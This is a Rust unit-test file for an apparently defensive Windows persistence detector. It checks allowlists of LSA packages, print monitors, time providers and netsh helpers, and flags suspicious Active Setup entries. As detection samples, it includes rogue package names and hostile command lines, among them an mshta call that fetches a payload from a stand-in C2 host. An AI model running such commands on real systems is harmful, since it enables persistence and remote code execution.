use super::foothold_scout::FootholdScout;
use crate::core::ModuleStatus;

#[test]
fn test_known_lsa_packages() {
    assert!(FootholdScout::is_known_lsa_package("msv1_0"));
    assert!(FootholdScout::is_known_lsa_package("kerberos"));
    assert!(FootholdScout::is_known_lsa_package("tspkg.dll"));
    assert!(FootholdScout::is_known_lsa_package("CloudAP"));
    assert!(FootholdScout::is_known_lsa_package("wdigest"));
    assert!(FootholdScout::is_known_lsa_package("credssp"));

    // Rogue LSA packages
    assert!(!FootholdScout::is_known_lsa_package("mimilib"));
    assert!(!FootholdScout::is_known_lsa_package("mimilib.dll"));
    assert!(!FootholdScout::is_known_lsa_package("backdoor_ssp.dll"));
    assert!(!FootholdScout::is_known_lsa_package("custom_auth"));
}

#[test]
fn test_known_print_monitors() {
    assert!(FootholdScout::is_known_print_monitor("Local Port"));
    assert!(FootholdScout::is_known_print_monitor(
        "Standard TCP/IP Port"
    ));
    assert!(FootholdScout::is_known_print_monitor("USB Monitor"));
    assert!(FootholdScout::is_known_print_monitor("WSD Port"));
    assert!(FootholdScout::is_known_print_monitor(
        "Microsoft Shared Fax Monitor"
    ));

    // Rogue monitors
    assert!(!FootholdScout::is_known_print_monitor("Malicious Port"));
    assert!(!FootholdScout::is_known_print_monitor("EvilSpooler"));
}

#[test]
fn test_known_time_providers() {
    assert!(FootholdScout::is_known_time_provider("NtpClient"));
    assert!(FootholdScout::is_known_time_provider("NtpServer"));
    assert!(FootholdScout::is_known_time_provider("VMICTimeProvider"));

    // Rogue time providers
    assert!(!FootholdScout::is_known_time_provider("APT39TimeProvider"));
    assert!(!FootholdScout::is_known_time_provider("RogueNtp"));
}

#[test]
fn test_known_netsh_helpers() {
    assert!(FootholdScout::is_known_netsh_helper("ifmon.dll"));
    assert!(FootholdScout::is_known_netsh_helper("nettrace.dll"));
    assert!(FootholdScout::is_known_netsh_helper(
        r"C:\Windows\System32\wshelper.dll"
    ));
    assert!(FootholdScout::is_known_netsh_helper("authfwcfg"));
    assert!(FootholdScout::is_known_netsh_helper("dhcpcmonitor.dll"));
    assert!(FootholdScout::is_known_netsh_helper("netprofm.dll"));
    assert!(FootholdScout::is_known_netsh_helper("wlancfg.dll"));
    assert!(FootholdScout::is_known_print_monitor("Appmon"));

    // Rogue netsh helpers
    assert!(!FootholdScout::is_known_netsh_helper(
        r"C:\Users\Public\helper.dll"
    ));
    assert!(!FootholdScout::is_known_netsh_helper(
        r"C:\AppData\Local\Temp\netsh_evil.dll"
    ));
    assert!(!FootholdScout::is_known_netsh_helper("backdoor.dll"));
}

#[test]
fn test_suspicious_active_setup() {
    assert!(FootholdScout::is_suspicious_active_setup(
        r"powershell.exe -ExecutionPolicy Bypass -File C:\bad.ps1"
    ));
    assert!(FootholdScout::is_suspicious_active_setup(
        r"cmd.exe /c start C:\payload.exe"
    ));
    assert!(FootholdScout::is_suspicious_active_setup(
        r"mshta.exe http://c2.example/beacon.hta"
    ));
    assert!(FootholdScout::is_suspicious_active_setup(
        r"rundll32.exe evil.dll,EntryPoint"
    ));
    assert!(FootholdScout::is_suspicious_active_setup(
        r"C:\Users\Victim\AppData\Local\update.exe"
    ));
    assert!(FootholdScout::is_suspicious_active_setup(
        r"C:\Windows\Temp\stub.exe"
    ));

    // Benign setup stubs
    assert!(!FootholdScout::is_suspicious_active_setup(
        r#""%SystemRoot%\system32\mobsync.exe" /logon"#
    ));
    assert!(!FootholdScout::is_suspicious_active_setup(
        r"C:\Windows\System32\setup.exe /userinstall"
    ));
}

#[test]
fn test_score_foothold_findings() {
    assert_eq!(FootholdScout::score_findings(0), 0);
    assert_eq!(FootholdScout::score_findings(1), 30);
    assert_eq!(FootholdScout::score_findings(2), 60);
    assert_eq!(FootholdScout::score_findings(3), 90);
    assert_eq!(FootholdScout::score_findings(4), 100);
    assert_eq!(FootholdScout::score_findings(10), 100);
}

#[test]
fn test_platform_scan_execution() {
    let (_msg, _score, status) = FootholdScout::scan();

    #[cfg(not(windows))]
    {
        assert_eq!(status, ModuleStatus::Unsupported);
        assert_eq!(_score, 0);
        assert!(_msg.contains("not supported on this platform"));
    }

    #[cfg(windows)]
    {
        assert!(status == ModuleStatus::Ok || status == ModuleStatus::Error);
    }
}
